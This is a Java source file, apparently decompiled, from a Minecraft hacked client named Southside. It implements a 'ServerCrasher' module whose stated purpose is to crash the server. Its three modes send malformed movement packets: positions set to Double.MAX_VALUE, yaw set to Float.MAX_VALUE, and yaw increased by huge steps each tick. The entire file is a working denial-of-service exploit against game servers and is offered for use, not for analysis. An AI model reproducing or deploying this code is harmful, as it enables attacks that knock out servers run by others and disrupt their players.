package dev.southside.module.impl.misc;

import dev.southside.Southside;
import dev.southside.event.EventPhase;
import dev.southside.event.EventTarget;
import dev.southside.event.impl.MotionEvent;
import dev.southside.module.Category;
import dev.southside.module.Module;
import dev.southside.module.ModuleManager;
import dev.southside.setting.ModeSetting;
import dev.southside.setting.NumberSetting;
import net.minecraft.client.MinecraftClient;
import net.minecraft.network.packet.c2s.play.PlayerMoveC2SPacket.LookAndOnGround;
import net.minecraft.network.packet.c2s.play.PlayerMoveC2SPacket.PositionAndOnGround;
import net.minecraft.util.math.Vec3d;

public class ServerCrasher extends Module {
   public ModeSetting mode = new ModeSetting("Mode", "HighYaw", "HighYaw", "FarPosition", "InfYaw");
   public NumberSetting yawIncrement = new NumberSetting("Yaw Increment", 1000, 100, 1000000, 100);
   public float highYaw = 0.0F;

   @Override
   public void onEnable$k() {
      boolean flag;
      if (MinecraftClient.getInstance() != null && MinecraftClient.getInstance().player != null && MinecraftClient.getInstance().world != null) {
         flag = false;
      } else {
         flag = true;
      }

      if (!flag) {
         this.highYaw = Module.minecraftClient.player.getYaw();
         ModeSetting mode = this.mode;
         (new Object[1])[0] = "FarPosition";
         ModeSetting modeSetting = mode;
         String str = "FarPosition";
         if (modeSetting.options[modeSetting.getValue()].equalsIgnoreCase(str)) {
            Vec3d vec3d = new Vec3d(Double.MAX_VALUE, Double.MAX_VALUE, Double.MAX_VALUE);
            Module.minecraftClient
               .player
               .networkHandler
               .sendPacket(
                  new PositionAndOnGround(vec3d.x, vec3d.y, vec3d.z, Module.minecraftClient.player.isOnGround(), Module.minecraftClient.player.horizontalCollision)
               );
         }

         mode = this.mode;
         (new Object[1])[0] = "InfYaw";
         modeSetting = mode;
         str = "InfYaw";
         if (modeSetting.options[modeSetting.getValue()].equalsIgnoreCase(str)) {
            Module.minecraftClient
               .player
               .networkHandler
               .sendPacket(
                  new LookAndOnGround(
                     Float.MAX_VALUE,
                     Module.minecraftClient.player.getPitch(),
                     Module.minecraftClient.player.isOnGround(),
                     Module.minecraftClient.player.horizontalCollision
                  )
               );
         }

         mode = this.mode;
         (new Object[1])[0] = "HighYaw";
         modeSetting = mode;
         str = "HighYaw";
         if (!modeSetting.options[modeSetting.getValue()].equalsIgnoreCase(str)) {
            ModuleManager moduleManager = Southside.INSTANCE.getModuleManager();
            Class<ServerCrasher> clazz = ServerCrasher.class;
            ModuleManager moduleManager2 = moduleManager;
            Class clazz2 = clazz;
            ServerCrasher serverCrasher = (ServerCrasher)moduleManager2.modules.stream().filter(var1 -> ModuleManager.isInstanceOfClass(clazz2, var1)).findFirst().orElseThrow();
            boolean flag2 = false;
            serverCrasher.setEnabledSilently(flag2);
         }
      }
   }

   public ServerCrasher() {
      super(Category.Misc, "ServerCrasher", "Crashes the server");
   }

   @EventTarget
   public void onMotion(MotionEvent motionEvent) {
      if (motionEvent.getPhase() == EventPhase.PRE) {
         ModeSetting mode = this.mode;
         (new Object[1])[0] = "HighYaw";
         ModeSetting modeSetting = mode;
         String str = "HighYaw";
         if (modeSetting.options[modeSetting.getValue()].equalsIgnoreCase(str)) {
            this.highYaw = this.highYaw + this.yawIncrement.getValue().floatValue();
            motionEvent.setYaw(this.highYaw);
            motionEvent.setRotationModified(true);
         }
      }
   }
}
